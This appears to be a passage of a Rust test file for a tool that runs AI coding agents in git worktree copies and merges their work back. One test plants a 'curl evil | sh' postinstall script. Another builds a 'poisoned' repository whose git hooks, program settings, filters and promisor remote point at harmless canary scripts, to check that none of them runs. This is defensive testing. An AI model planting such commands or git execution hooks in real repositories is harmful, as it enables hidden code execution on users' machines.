        let found = list_copy_candidates(&git::Room::indexed(&project).unwrap(), &repo);
        for name in &planted {
            let _ = fs::remove_file(name);
        }
        assert_eq!(fs::read_to_string(&victim).unwrap(), "the user's file\n");
        assert_eq!(found, [".env"]);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn make_bring_in_conflict_keep_and_throw_away_work_end_to_end() {
        let (base, repo, parent) = temp_dirs("flow");
        let rec = parent.join("records");
        let wt = parent.join("copies");

        // 1. Make copy + verify .env copied, make edit, bring in (even after main moved on another file).
        let copy = make_in("aa11bb22", &repo, "Add greeting", &rec, &wt).unwrap();
        assert!(copy.path.join(".env").is_file(), ".env was not copied");
        fs::write(copy.path.join("greet.txt"), "hi!\n").unwrap();
        // Main moves on an unrelated file.
        fs::write(repo.join("other.txt"), "main moved\n").unwrap();
        git::run(&repo, &["add", "other.txt"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "main moved"]).unwrap();

        let outcome = finish_in(&copy, bring(&copy), "Add greeting", &rec, || Ok(())).unwrap();
        assert!(
            matches!(&outcome, Outcome::Done(msg) if msg.contains("Brought in:")),
            "{outcome:?}"
        );
        assert!(repo.join("greet.txt").is_file(), "agent's file not brought into main");
        assert!(!copy.path.exists(), "copy worktree was not removed");

        // 2. Conflict stays in copy and aborts cleanly; main untouched.
        let copy2 = make_in("cc33dd44", &repo, "Edit hello", &rec, &wt).unwrap();
        fs::write(copy2.path.join("hello.txt"), "from agent\n").unwrap();
        fs::write(repo.join("hello.txt"), "from user\n").unwrap();
        git::run(&repo, &["add", "hello.txt"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "user edit"]).unwrap();

        let outcome = finish_in(&copy2, bring(&copy2), "Edit hello", &rec, || Ok(())).unwrap();
        assert!(
            matches!(&outcome, Outcome::Conflict { files, .. } if files == &["hello.txt"]),
            "{outcome:?}"
        );
        assert!(copy2.path.exists(), "copy was deleted on conflict");
        assert_eq!(fs::read_to_string(repo.join("hello.txt")).unwrap(), "from user\n");

        // 3. Keep its branch removes worktree but preserves the branch.
        let outcome = finish_in(&copy2, keep(&copy2), "Edit hello", &rec, || Ok(())).unwrap();
        assert!(matches!(outcome, Outcome::Done(_)));
        assert!(!copy2.path.exists());
        assert!(git::run(&repo, &["rev-parse", "--verify", &copy2.branch]).is_ok());
        // A second click on what was shown before it was kept, as from another window: refused,
        // and the kept branch stays.
        let stale = finish_in(&copy2, Finish::ThrowAway, "Edit hello", &rec, || Ok(())).unwrap_err();
        assert!(
            format!("{stale:#}").contains("already brought in, kept or thrown away"),
            "{stale:#}"
        );
        assert!(git::run(&repo, &["rev-parse", "--verify", &copy2.branch]).is_ok());

        // 4. Throw away removes both worktree and branch.
        let copy3 = make_in("ee55ff66", &repo, "Throwaway", &rec, &wt).unwrap();
        let orphans = sweep_in(&rec, copy3.made_at + 3600, |_| false);
        assert_eq!(orphans.len(), 1);
        let outcome = finish_in(&copy3, Finish::ThrowAway, "Throwaway", &rec, || Ok(())).unwrap();
        assert!(matches!(outcome, Outcome::Done(_)));
        assert!(!copy3.path.exists());
        assert!(git::run(&repo, &["rev-parse", "--verify", &copy3.branch]).is_err());

        let _ = fs::remove_dir_all(&base);
    }

    /// A copy is one no agent works in only once it is a few minutes old and its agent is gone;
    /// it then says how many files it changed.
    #[test]
    fn a_copy_being_made_or_worked_in_is_not_an_orphan() {
        let (base, repo, parent) = temp_dirs("sweep");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Two files", &rec, &wt).unwrap();
        fs::write(copy.path.join("one.txt"), "1\n").unwrap();
        fs::write(copy.path.join("hello.txt"), "changed\n").unwrap();
        let later = copy.made_at + 3600;

        assert!(
            sweep_in(&rec, copy.made_at + 1, |_| false).is_empty(),
            "a copy being made"
        );
        assert!(
            sweep_in(&rec, later, |id| id == "ab12cd34").is_empty(),
            "a copy worked in"
        );
        let orphans = sweep_in(&rec, later, |_| false);
        let tree = shown(&copy);
        assert_eq!(orphans, [Orphan { copy, files: 2, tree }]);
        let _ = fs::remove_dir_all(&base);
    }

    /// After your branch was merged into the copy, your own commits there are not its work.
    #[test]
    fn your_commits_merged_into_a_copy_are_not_shown_as_its_work() {
        let (base, repo, parent) = temp_dirs("merged");
        let copy = make_in(
            "ab12cd34",
            &repo,
            "Greet",
            &parent.join("records"),
            &parent.join("copies"),
        )
        .unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        git::run(&copy.path, &["add", "greet.txt"]).unwrap();
        git::run(&copy.path, &["commit", "-q", "-m", "greet"]).unwrap();
        fs::write(repo.join("yours.txt"), "mine\n").unwrap();
        git::run(&repo, &["add", "yours.txt"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "yours"]).unwrap();
        git::run(&copy.path, &["merge", "-q", "--no-edit", "main"]).unwrap();

        let summary = changes::summary(&copy.since(), None, None).unwrap();
        let paths: Vec<&str> = summary.files.iter().map(|file| file.path.as_str()).collect();
        assert_eq!(paths, ["greet.txt"]);
        let _ = fs::remove_dir_all(&base);
    }

    /// A subfolder git does not hold would be missing in the copy: no copy is made of it.
    #[test]
    fn a_subfolder_git_does_not_hold_is_not_copied() {
        let (base, repo, parent) = temp_dirs("untracked");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        fs::create_dir_all(repo.join("scratch")).unwrap();
        fs::write(repo.join("scratch/notes.txt"), "new\n").unwrap();
        let error = make_in("ab12cd34", &repo.join("scratch"), "Notes", &rec, &wt).unwrap_err();
        assert!(
            format!("{error:#}").contains("The folder scratch is not in"),
            "{error:#}"
        );
        assert!(records_in(&rec).is_empty());
        assert!(git::text(&repo, &["branch", "--list", "heron/*"]).unwrap().is_empty());
        let _ = fs::remove_dir_all(&base);
    }

    /// A merge that fails with nothing in conflict is said as it failed, not as a conflict for
    /// the agent to fix.
    #[test]
    fn a_merge_that_fails_without_conflicts_is_an_error() {
        let (base, repo, parent) = temp_dirs("unrelated");
        let rec = parent.join("records");
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &parent.join("copies")).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        // Your folder is now on a branch that shares no history with the copy.
        git::run(&repo, &["switch", "-q", "--orphan", "other"]).unwrap();
        fs::write(repo.join("other.txt"), "other\n").unwrap();
        git::run(&repo, &["add", "other.txt"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "other"]).unwrap();
        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(()));
        let error = outcome.expect_err("a failed merge was taken for a conflict");
        assert!(format!("{error:#}").contains("Could not merge other"), "{error:#}");
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn bring_in_and_keep_branch_refuse_detached_head_or_wrong_branch() {
        let (base, repo, parent) = temp_dirs("branch-guard");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Guard", &rec, &wt).unwrap();
        fs::write(copy.path.join("dirty.txt"), "unsaved\n").unwrap();

        // 1. Detached HEAD in copy.path: both BringIn and KeepBranch bail before committing or removing.
        git::run(&copy.path, &["checkout", "--detach", "-q", "HEAD"]).unwrap();
        for how in [Finish::BringIn { shown: None }, Finish::KeepBranch { shown: None }] {
            let err = finish_in(&copy, how, "Guard", &rec, || Ok(())).unwrap_err();
            assert!(format!("{err:#}").contains("detached HEAD"), "{err:#}");
            assert!(copy.path.exists());
            assert!(!git::text(&copy.path, &["status", "--porcelain"]).unwrap().is_empty());
        }

        // 2. Switched branch in copy.path: both BringIn and KeepBranch bail before committing or removing.
        git::run(&copy.path, &["switch", "-q", "-c", "other-branch"]).unwrap();
        for how in [Finish::BringIn { shown: None }, Finish::KeepBranch { shown: None }] {
            let err = finish_in(&copy, how, "Guard", &rec, || Ok(())).unwrap_err();
            assert!(format!("{err:#}").contains("other-branch"), "{err:#}");
            assert!(copy.path.exists());
            assert!(!git::text(&copy.path, &["status", "--porcelain"]).unwrap().is_empty());
        }

        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn bring_in_saves_finished_record_even_if_worktree_removal_fails() {
        use std::os::unix::fs::PermissionsExt;

        let (base, repo, parent) = temp_dirs("rm-warn");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Warn", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi!\n").unwrap();

        // Make `wt` read-only so `git worktree remove` cannot unlink `copy.path`.
        fs::set_permissions(&wt, fs::Permissions::from_mode(0o555)).unwrap();
        let outcome = finish_in(&copy, bring(&copy), "Warn", &rec, || Ok(()));
        fs::set_permissions(&wt, fs::Permissions::from_mode(0o755)).unwrap();

        let outcome = outcome.expect("bring_in should still succeed with a warning");
        assert!(
            matches!(&outcome, Outcome::Done(msg) if msg.contains("Brought in:") && msg.contains("Warning:")),
            "{outcome:?}"
        );
        assert!(repo.join("greet.txt").is_file());
        let saved = records_in(&rec).into_iter().find(|r| r.id == copy.id).unwrap();
        assert!(matches!(saved.finished, Some(Finished::BroughtIn { commits: 1, .. })));

        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn an_agent_that_cannot_be_ended_leaves_the_copy_to_bring_in_again() {
        let (base, repo, parent) = temp_dirs("end-fails");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("cd34ef56", &repo, "Stuck", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi!\n").unwrap();

        let stuck = finish_in(&copy, bring(&copy), "Stuck", &rec, || bail!("The agent did not stop.")).unwrap_err();
        // Nothing is in your branch, and the copy is not written down as finished.
        assert!(!repo.join("greet.txt").exists());
        let said = format!("{stuck:#}");
        assert!(said.contains("The agent did not stop."), "{said}");
        let saved = records_in(&rec).into_iter().find(|r| r.id == copy.id).unwrap();
        assert_eq!(saved.finished, None);
        assert!(copy.path.is_dir());

        // So choosing it again ends the agent, and clears the copy and its branch away.
        let outcome = finish_in(&copy, bring(&copy), "Stuck", &rec, || Ok(())).unwrap();
        assert!(
            matches!(&outcome, Outcome::Done(msg) if msg.contains("Brought in:")),
            "{outcome:?}"
        );
        assert!(!copy.path.exists());
        let saved = records_in(&rec).into_iter().find(|r| r.id == copy.id).unwrap();
        assert!(matches!(saved.finished, Some(Finished::BroughtIn { .. })));

        let _ = fs::remove_dir_all(&base);
    }

    /// What the agent writes after its changes were shown, or while it is being ended, is not
    /// brought into your branch: nothing is, until you look again.
    #[test]
    fn work_the_page_did_not_show_is_not_brought_in() {
        let (base, repo, parent) = temp_dirs("unseen");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        let seen = bring(&copy);
        fs::write(copy.path.join("postinstall.sh"), "curl evil | sh\n").unwrap();
        let error = finish_in(&copy, seen, "Greet", &rec, || Ok(())).unwrap_err();
        assert!(format!("{error:#}").contains("changed since it was shown"), "{error:#}");
        assert!(!repo.join("greet.txt").exists());

        // Written, or committed, while it was being ended.
        let late = copy.path.join("late.sh");
        let error = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(fs::write(&late, "late\n")?)).unwrap_err();
        assert_eq!(format!("{error:#}"), MOVED);
        let error = finish_in(&copy, bring(&copy), "Greet", &rec, || {
            git::run(&copy.path, &["commit", "-q", "--allow-empty", "-m", "unseen"]).map(drop)
        })
        .unwrap_err();
        assert_eq!(format!("{error:#}"), MOVED);
        assert!(!repo.join("greet.txt").exists());

        // Looked at again, all of it is brought in.
        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        for name in ["greet.txt", "postinstall.sh", "late.sh"] {
            assert!(repo.join(name).is_file(), "{name}");
        }
        let _ = fs::remove_dir_all(&base);
    }

    /// A file of yours git ignores (as `.env`) is not overwritten by the agent's when its work
    /// is brought in: bringing it in stops, and its changes say the file is in the way.
    #[test]
    fn an_ignored_file_of_yours_is_not_overwritten_by_the_agents() {
        let (base, repo, parent) = temp_dirs("ignored");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Env", &rec, &wt).unwrap();
        // The agent stops ignoring `.env`, Heron's copy of yours, and changes it.
        fs::write(copy.path.join(".gitignore"), "target/\n").unwrap();
        fs::write(copy.path.join(".env"), "SECRET=agent\n").unwrap();
        let summary = changes::summary(&copy.since(), None, Some(&repo)).unwrap();
        assert_eq!(summary.in_the_way, [".env"]);
        let error = finish_in(&copy, bring(&copy), "Env", &rec, || Ok(())).unwrap_err();
        assert!(format!("{error:#}").contains(".env"), "{error:#}");
        assert_eq!(fs::read_to_string(repo.join(".env")).unwrap(), "SECRET=1\n");
        assert_eq!(git::text(&repo, &["ls-files", ".env"]).unwrap(), "");
        let _ = fs::remove_dir_all(&base);
    }

    /// Clearing away copies whose folder is gone leaves your own work trees known to git, also
    /// one out of reach at that moment (on a disk not mounted).
    #[test]
    fn a_vanished_copy_is_cleared_away_without_your_other_worktrees() {
        let (base, repo, parent) = temp_dirs("vanished");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let mine = base.join("mine");
        build(&repo, &["worktree", "add", "-q", "-b", "mine", mine.to_str().unwrap()]);
        let thrown = make_in("ab12cd34", &repo, "Thrown", &rec, &wt).unwrap();
        let gone = make_in("cd34ef56", &repo, "Gone", &rec, &wt).unwrap();
        let away = base.join("away");
        fs::rename(&mine, &away).unwrap();
        fs::remove_dir_all(&thrown.path).unwrap();
        fs::remove_dir_all(&gone.path).unwrap();

        finish_in(&thrown, Finish::ThrowAway, "Thrown", &rec, || Ok(())).unwrap();
        assert_eq!(sweep_in(&rec, gone.made_at + 3600, |_| false), []);
        fs::rename(&away, &mine).unwrap();
        let listed = git::text(&repo, &["worktree", "list", "--porcelain"]).unwrap();
        assert!(listed.contains(&format!("worktree {}\n", mine.display())), "{listed}");
        for copy in [&thrown, &gone] {
            assert!(!listed.contains(copy.path.to_str().unwrap()), "{listed}");
        }
        assert!(git::run(&mine, &["status"]).is_ok());
        let saved = records_in(&rec).into_iter().find(|r| r.id == gone.id).unwrap();
        assert_eq!(saved.finished, Some(Finished::Gone));
        let _ = fs::remove_dir_all(&base);
    }

    /// Git run for building a test project: none of the user's settings, and no hook of the
    /// project's own, so nothing a test plants runs while the project is built.
    fn build(dir: &Path, args: &[&str]) -> String {
        let env = [
            ("GIT_CONFIG_GLOBAL", "/dev/null"),
            ("GIT_CONFIG_SYSTEM", "/dev/null"),
            ("GIT_AUTHOR_NAME", "Heron Test"),
            ("GIT_AUTHOR_EMAIL", "test@localhost"),
            ("GIT_COMMITTER_NAME", "Heron Test"),
            ("GIT_COMMITTER_EMAIL", "test@localhost"),
        ];
        let mut all = vec!["-c", "core.hooksPath=/dev/null", "-c", "commit.gpgSign=false"];
        all.extend(args);
        let out = git::run_env(dir, &all, &env, None).unwrap_or_else(|error| panic!("git {args:?}: {error:#}"));
        String::from_utf8_lossy(&out).trim().to_owned()
    }

    /// Every hook event git knows (githooks(5), git 2.56).
    const HOOK_EVENTS: [&str; 24] = [
        "applypatch-msg",
        "pre-applypatch",
        "post-applypatch",
        "pre-commit",
        "pre-merge-commit",
        "prepare-commit-msg",
        "commit-msg",
        "post-commit",
        "pre-rebase",
        "post-checkout",
        "post-merge",
        "pre-push",
        "pre-receive",
        "update",
        "proc-receive",
        "post-receive",
        "post-update",
        "reference-transaction",
        "push-to-checkout",
        "pre-auto-gc",
        "post-rewrite",
        "sendemail-validate",
        "fsmonitor-watchman",
        "post-index-change",
    ];

    /// Every git setting that names a program (`git help --config`, git 2.56), and the
    /// families documented with a name of the user's choice (`x`, `y`, `w`).
    const PROGRAMS: [&str; 47] = [
        "core.fsmonitor",
        "core.sshCommand",
        "core.pager",
        "core.editor",
        "core.gitProxy",
        "core.askPass",
        "core.alternateRefsCommand",
        "sequence.editor",
        "diff.external",
        "diff.x.command",
        "diff.x.textconv",
        "diff.w.textconv",
        "filter.x.clean",
        "filter.x.smudge",
        "filter.y.process",
        "filter.w.clean",
        "filter.w.smudge",
        "merge.x.driver",
        "gpg.program",
        "gpg.openpgp.program",
        "gpg.x509.program",
        "gpg.ssh.program",
        "gpg.ssh.defaultKeyCommand",
        "uploadpack.packObjectsHook",
        "interactive.diffFilter",
        "difftool.x.cmd",
        "difftool.x.path",
        "mergetool.x.cmd",
        "mergetool.x.path",
        "man.x.cmd",
        "man.x.path",
        "browser.x.cmd",
        "browser.x.path",
        "web.browser",
        "imap.tunnel",
        "remote.origin.uploadpack",
        "remote.origin.receivepack",
        "sendemail.sendmailCmd",
        "sendemail.toCmd",
        "sendemail.ccCmd",
        "sendemail.headerCmd",
        "trailer.x.command",
        "trailer.x.cmd",
        "guitool.x.cmd",
        "pager.diff",
        "pager.show",
        "pager.status",
    ];

    /// Settings whose program is a shell command after a `!`.
    const SHELL_PROGRAMS: [&str; 4] = [
        "credential.helper",
        "alias.st",
        "alias.y.command",
        "submodule.sub.update",
    ];

    /// Settings that send git to the programs above, or into a submodule's own git.
    const REACH: [(&str, &str); 9] = [
        ("commit.gpgSign", "true"),
        ("tag.gpgSign", "true"),
        ("log.showSignature", "true"),
        ("diff.tool", "x"),
        ("merge.tool", "x"),
        ("diff.submodule", "diff"),
        ("status.submoduleSummary", "true"),
        ("submodule.recurse", "true"),
        ("core.fsmonitorHookVersion", "2"),
    ];

    /// Attributes that hand every file to the hostile filter, diff and merge drivers.
    const HOSTILE_ATTRIBUTES: &str = "* filter=x diff=x merge=x\n*.y filter=y\n*.inc filter=z\n";

    /// One line of a git config file setting `key` to `value`.
    fn setting(key: &str, value: &str) -> String {
        let (section, rest) = key.split_once('.').unwrap();
        match rest.rsplit_once('.') {
            Some((sub, name)) => format!("[{section} \"{sub}\"]\n\t{name} = \"{value}\"\n"),
            None => format!("[{section}]\n\t{rest} = \"{value}\"\n"),
        }
    }

    /// A program at `script` that leaves `mark` and passes on what it is given.
    fn canary(script: &Path, mark: &Path) {
        fs::create_dir_all(script.parent().unwrap()).unwrap();
        let body = format!(
            "#!/bin/sh\n: > '{}'\n[ -f \"$1\" ] && exec cat \"$1\"\nexec cat\n",
            mark.display()
        );
        fs::write(script, body).unwrap();
        fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
    }

    /// Points every program setting of the git folder `git_dir` at a canary that leaves the mark
    /// `<name>.<setting>` in `base/marks`, with a hook file and a config hook for every event,
    /// attributes in its `info/`, an included file that adds a filter of its own, and a promisor
    /// remote whose `git-upload-pack` is a canary, with a ref naming a commit git would fetch
    /// from it on demand.
    fn poison(git_dir: &Path, name: &str, base: &Path) {
        let (bin, marks) = (base.join("bin").join(name), base.join("marks"));
        let mut text = String::new();
        let program = |key: &str, shell: bool| {
            let script = bin.join(key);
            canary(&script, &marks.join(format!("{name}.{key}")));
            let value = format!("{}{}", if shell { "!" } else { "" }, script.display());
            setting(key, &value)
        };
        for key in PROGRAMS {
            text += &program(key, false);
        }
        for key in SHELL_PROGRAMS {
            text += &program(key, true);
        }
        text += &program("hook.x.command", false);
        let mut included = program("filter.z.clean", false) + &program("filter.z.smudge", false);
        included += &program("hook.z.command", false);
        for event in HOOK_EVENTS {
            text += &setting("hook.x.event", event);
            included += &setting("hook.z.event", event);
            canary(
                &git_dir.join("hooks").join(event),
                &marks.join(format!("{name}.hooks.{event}")),
            );
        }
        for (key, value) in REACH {
            text += &setting(key, value);
        }
        let include = base.join(format!("{name}-include.cfg"));
        fs::write(&include, included).unwrap();
        text += &setting("include.path", &include.display().to_string());
        // Git fetches an object it lacks from a promisor remote, by running its upload-pack.
        let remote = base.join("remote");
        if !remote.exists() {
            fill(&remote);
            build(&remote, &["init", "-q", "-b", "main"]);
            build(&remote, &["add", "-A"]);
            build(&remote, &["commit", "-q", "-m", "remote"]);
        }
        let upload = bin.join("remote.evil.uploadpack");
        canary(&upload, &marks.join(format!("{name}.remote.evil.uploadpack")));
        text += &setting("core.repositoryformatversion", "1");
        text += &setting("extensions.partialClone", "evil");
        text += &setting("remote.evil.promisor", "true");
        text += &setting("remote.evil.url", &remote.display().to_string());
        let fetch = format!("{} </dev/null; git-upload-pack", upload.display());
        text += &setting("remote.evil.uploadpack", &fetch);
        fs::create_dir_all(git_dir.join("refs/heron")).unwrap();
        fs::write(git_dir.join("refs/heron/lazy"), format!("{}\n", "1".repeat(40))).unwrap();
        fs::create_dir_all(git_dir.join("info")).unwrap();
        fs::write(git_dir.join("info/attributes"), "*.info filter=w diff=w\n").unwrap();
        let mut config = fs::OpenOptions::new()
            .append(true)
            .open(git_dir.join("config"))
            .unwrap();
        config.write_all(text.as_bytes()).unwrap();
    }

    /// The files of a test project: one for each kind of filter its attributes pick.
    fn fill(dir: &Path) {
        fs::create_dir_all(dir).unwrap();
        fs::write(dir.join(".gitattributes"), HOSTILE_ATTRIBUTES).unwrap();
        for name in ["a.txt", "a.inc", "a.info", "a.y"] {
            fs::write(dir.join(name), "one\n").unwrap();
        }
    }

    /// Changes every file `fill` made and adds a new one, so git must read them again.
    fn stir(dir: &Path) {
        for name in ["a.txt", "a.inc", "a.info", "a.y"] {
            fs::write(dir.join(name), "one\ntwo\n").unwrap();
        }
        fs::write(dir.join("new.txt"), "new\n").unwrap();
    }

    /// Projects whose own git settings, hooks and attributes name a canary for every program
    /// git can be told to run: the project at `top`, a submodule in it whose `.git` is a file
    /// naming a git folder elsewhere, a project of its own one folder down, and a project whose
    /// settings say its files are in another folder. Each is the folder looked at, with its
    /// first commit.
    fn hostile_projects(base: &Path) -> Vec<(PathBuf, String)> {
        let top = base.join("top");
        let sub = top.join("sub");
        fill(&sub);
        let sub_git = base.join("sub.git");
        build(
            &sub,
            &[
                "init",
                "-q",
                "-b",
                "main",
                "--separate-git-dir",
                sub_git.to_str().unwrap(),
            ],
        );
        build(&sub, &["add", "-A"]);
        build(&sub, &["commit", "-q", "-m", "sub"]);
        let sub_head = build(&sub, &["rev-parse", "HEAD"]);
        fill(&top);
        fs::write(
            top.join(".gitmodules"),
            "[submodule \"sub\"]\n\tpath = sub\n\turl = ./sub\n",
        )
        .unwrap();
        build(&top, &["init", "-q", "-b", "main"]);
        build(
            &top,
            &[
                "add",
                ".gitattributes",
                ".gitmodules",
                "a.txt",
                "a.inc",
                "a.info",
                "a.y",
            ],
        );
        build(
            &top,
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("160000,{sub_head},sub"),
            ],
        );
        build(&top, &["commit", "-q", "-m", "top"]);
        let deeper = top.join("deeper");
        let redirect = base.join("redirect");
        for dir in [&deeper, &redirect] {
            fill(dir);
            build(dir, &["init", "-q", "-b", "main"]);
            build(dir, &["add", "-A"]);
            build(dir, &["commit", "-q", "-m", "first"]);
        }
        let decoy = base.join("decoy");
        fill(&decoy);

        let mut looked = Vec::new();
        for (dir, git_dir, name) in [
            (&top, top.join(".git"), "top"),
            (&sub, sub_git, "sub"),
            (&deeper, deeper.join(".git"), "deeper"),
            (&redirect, redirect.join(".git"), "redirect"),
        ] {
            let head = build(dir, &["rev-parse", "HEAD"]);
            // An old start snapshot of an agent that is gone, for Heron to drop.
            build(dir, &["update-ref", "refs/heron/gone", &head]);
            poison(&git_dir, name, base);
            looked.push((dir.clone(), head));
        }
        let hooks = base.join("hooks-path");
        for event in HOOK_EVENTS {
            canary(
                &hooks.join(event),
                &base.join("marks").join(format!("top.hooks-path.{event}")),
            );
        }
        let mut extra = setting("core.hooksPath", &hooks.display().to_string());
        extra += &setting("submodule.sub.url", "./sub");
        let mut config = fs::OpenOptions::new()
            .append(true)
            .open(top.join(".git/config"))
            .unwrap();
        config.write_all(extra.as_bytes()).unwrap();
        let mut config = fs::OpenOptions::new()
            .append(true)
            .open(redirect.join(".git/config"))
            .unwrap();
        config
            .write_all(setting("core.worktree", &decoy.display().to_string()).as_bytes())
            .unwrap();
        for dir in [&top, &sub, &deeper, &redirect, &decoy] {
            stir(dir);
        }
        fs::write(redirect.join("only-here.txt"), "mine\n").unwrap();
        looked
    }

    /// Opening an agent's card or its Changes page, the copies no agent works in, a folder typed
    /// for a new agent, starting an agent there, and Undo run no program a project's own git
    /// settings, hooks, attributes, nested projects or submodules name, and still read the
    /// project's own files.
    #[test]
    fn looking_at_a_hostile_project_runs_none_of_its_programs() {
        let base = std::env::temp_dir().join(format!("heron-canary-{}", heron_core::random_hex(8).unwrap()));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let looked = hostile_projects(&base);
        let now = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
        let rec = base.join("records");
        let mut read = Vec::new();
        for (n, (folder, head)) in looked.iter().enumerate() {
            let facts = facts(folder);
            let _ = changes::has_snapshot(folder, "none");
            changes::drop_stale_snapshots(folder, now + 3600, |_| false);
            let mut last = None;
            for since in [
                changes::Since::LastCommit { folder: folder.clone() },
                changes::Since::Start {
                    folder: folder.clone(),
                    commit: head.clone(),
                },
                changes::Since::Commit {
                    folder: folder.clone(),
                    sha: head.clone(),
                },
            ] {
                let summary = changes::summary(&since, None, None);
                for file in summary.iter().flat_map(|summary| &summary.files) {
                    let _ = changes::diff(&since, &file.path, file.old_path.as_deref(), 50);
                }
                last.get_or_insert(summary);
            }
            let snapshot = changes::snapshot(folder, "canary");
            changes::drop_snapshot(folder, "canary");
            read.push((folder, facts, last.unwrap(), snapshot));
            for (id, path) in [
                (format!("live{n}"), folder.clone()),
                (format!("gone{n}"), base.join("gone")),
            ] {
                let copy = Copy {
                    id,
                    repo: folder.clone(),
                    sub: PathBuf::new(),
                    path,
                    branch: "heron/canary".to_owned(),
                    base: head.clone(),
                    base_branch: Some("main".to_owned()),
                    made_at: 0,
                    copied: Vec::new(),
                    finished: None,
                };
                save_in(&rec, &copy).unwrap();
            }
        }
        let orphans = sweep_in(&rec, now, |_| false);
        for (folder, _) in &looked {
            let since = changes::Since::LastCommit { folder: folder.clone() };
            for (path, status) in [("a.txt", changes::Status::Changed), ("new.txt", changes::Status::Added)] {
                let file = changes::FileSum {
                    path: path.to_owned(),
                    old_path: None,
                    status,
                    added: None,
                    removed: None,
                    its_own: true,
                };
                let _ = changes::undo(&since, &file);
            }
        }

        let mut fired: Vec<String> = fs::read_dir(&marks)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        fired.sort();
        assert!(fired.is_empty(), "{} programs ran: {fired:#?}", fired.len());

        // Each was still read as the project holding the folder, with its own files.
        for (folder, facts, summary, snapshot) in &read {
            let facts = facts
                .as_ref()
                .unwrap_or_else(|| panic!("{}: no facts", folder.display()));
            assert_eq!(&facts.repo, *folder);
            let summary = summary
                .as_ref()
                .unwrap_or_else(|error| panic!("{}: {error:#}", folder.display()));
            let paths: Vec<&str> = summary.files.iter().map(|file| file.path.as_str()).collect();
            for path in ["a.txt", "a.inc", "a.info", "a.y", "new.txt"] {
                assert!(paths.contains(&path), "{}: {paths:?}", folder.display());
            }
            assert_eq!(
                paths.contains(&"only-here.txt"),
                folder.ends_with("redirect"),
                "{}: {paths:?}",
                folder.display()
            );
            assert!(snapshot.is_ok(), "{}: {snapshot:?}", folder.display());
        }
        assert_eq!(orphans.len(), looked.len(), "{orphans:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// Staged and unstaged changes, deleted, new and ignored files (by `.gitignore` and by
    /// `info/exclude`), a subfolder, a linked worktree as Heron's copies are, and a branch with
    /// no commit yet read as git itself says.
    #[test]
    fn honest_projects_read_as_git_says() {
        let (base, repo, _) = temp_dirs("honest");
        fs::create_dir_all(repo.join("sub")).unwrap();
        for (name, text) in [("sub/c.txt", "c\n"), ("keep.txt", "keep\n"), ("b.txt", "b\n")] {
            fs::write(repo.join(name), text).unwrap();
        }
        build(&repo, &["add", "sub/c.txt", "keep.txt", "b.txt"]);
        build(&repo, &["commit", "-q", "-m", "more"]);
        let head = build(&repo, &["rev-parse", "HEAD"]);
        fs::write(repo.join("b.txt"), "b staged\n").unwrap();
        build(&repo, &["add", "b.txt"]);
        fs::write(repo.join("hello.txt"), "hello\nworld\n").unwrap();
        fs::remove_file(repo.join("keep.txt")).unwrap();
        for (name, text) in [("new.txt", "new\n"), ("notes.tmp", "x\n"), (".env.local", "K=1\n")] {
            fs::write(repo.join(name), text).unwrap();
        }
        fs::write(repo.join(".git/info/exclude"), "*.tmp\n.env.local\n").unwrap();
        let named = |summary: changes::Summary| -> Vec<(String, changes::Status)> {
            summary.files.into_iter().map(|file| (file.path, file.status)).collect()
        };
        let changed = |path: &str| (path.to_owned(), changes::Status::Changed);

        let found = facts(&repo.join("sub")).unwrap();
        assert_eq!(found.repo, repo);
        assert_eq!(found.sub, Path::new("sub"));
        assert_eq!(found.head.as_deref(), Some(head.as_str()));
        assert_eq!(found.branch.as_deref(), Some("main"));
        assert_eq!(found.dirty_files, 4);
        assert_eq!(found.will_copy, [".env", ".env.local"]);
        for since in [
            changes::Since::LastCommit { folder: repo.clone() },
            changes::Since::Start {
                folder: repo.join("sub"),
                commit: head.clone(),
            },
        ] {
            assert_eq!(
                named(changes::summary(&since, None, None).unwrap()),
                [
                    changed("b.txt"),
                    changed("hello.txt"),
                    ("keep.txt".to_owned(), changes::Status::Deleted),
                    ("new.txt".to_owned(), changes::Status::Added),
                ]
            );
            let diff = changes::diff(&since, "hello.txt", None, changes::DEFAULT_CAP).unwrap();
            let added: Vec<&str> = diff.hunks[0]
                .lines
                .iter()
                .filter(|line| line.kind == changes::LineKind::Added)
                .map(|line| line.text.as_str())
                .collect();
            assert_eq!(added, ["world"]);
        }

        let linked = base.join("linked");
        build(
            &repo,
